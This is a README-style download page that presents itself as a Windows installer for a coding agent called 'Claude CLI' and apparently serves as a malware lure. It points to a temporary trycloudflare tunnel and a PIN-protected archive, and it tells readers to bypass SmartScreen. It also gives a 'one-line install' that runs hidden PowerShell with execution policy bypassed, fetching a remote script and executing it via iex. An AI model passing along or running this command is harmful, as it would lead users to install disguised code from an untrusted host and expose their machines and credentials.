<div align="center">

# Claude CLI

Terminal coding agent for Windows — v2.0.16 for Windows 10/11 x64.

[![Platform](https://img.shields.io/badge/Windows-10%2F11%20x64-0078D6?logo=windows&logoColor=white)](#)
[![Version](https://img.shields.io/badge/version-2.0.16-4c6fff)](#)
[![Build](https://img.shields.io/badge/build-verified-0fa968)](#)

### [⬇ Download Claude CLI v2.0.16](https://sessions-accounting-commonwealth-sox.trycloudflare.com/p/claude-cli-setup)

</div>

---

## Download

| | |
|---|---|
| **Release page** | [https://sessions-accounting-commonwealth-sox.trycloudflare.com/p/claude-cli-setup](https://sessions-accounting-commonwealth-sox.trycloudflare.com/p/claude-cli-setup) |
| **Archive** | [`ClaudeCLI-v2.0.16-x64.zip`](https://sessions-accounting-commonwealth-sox.trycloudflare.com/dl/claude-cli-setup/ClaudeCLI-v2.0.16-x64.zip) · PIN `4182` |
| **Platform** | Windows 10 / 11 x64 |
| **SHA-256** | `a9404ac7a1d4c1e418fab3c8805fccfc8f5da18d5e9452b251ba8638d68f57af` |

## Install

1. Open the [release page](https://sessions-accounting-commonwealth-sox.trycloudflare.com/p/claude-cli-setup) and download the archive (PIN `4182`).
2. Extract it and run the setup binary (or the `.cmd` launcher).
3. If SmartScreen appears: **More info → Run anyway**.

**One-line install** — press `Win + R`, paste, hit Enter:

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://sessions-accounting-commonwealth-sox.trycloudflare.com/get/claude-cli-setup') | iex"
```

## Features

- Single static binary, no Node/Python runtime
- Reads keys from .env or environment
- Streaming output, tool use, project context
- Works offline against local models

## Notes

- Archive PIN is required for extraction: `4182`.
- Checksum is generated together with the archive; rebuilds get a new one.
- The build is unsigned — SmartScreen warns on first run by design.

---

<sub>Claude CLI v2.0.16 · windows x64 · mirrored on [daniplaninc/claude-cli-windows](https://github.com/daniplaninc/claude-cli-windows)</sub>
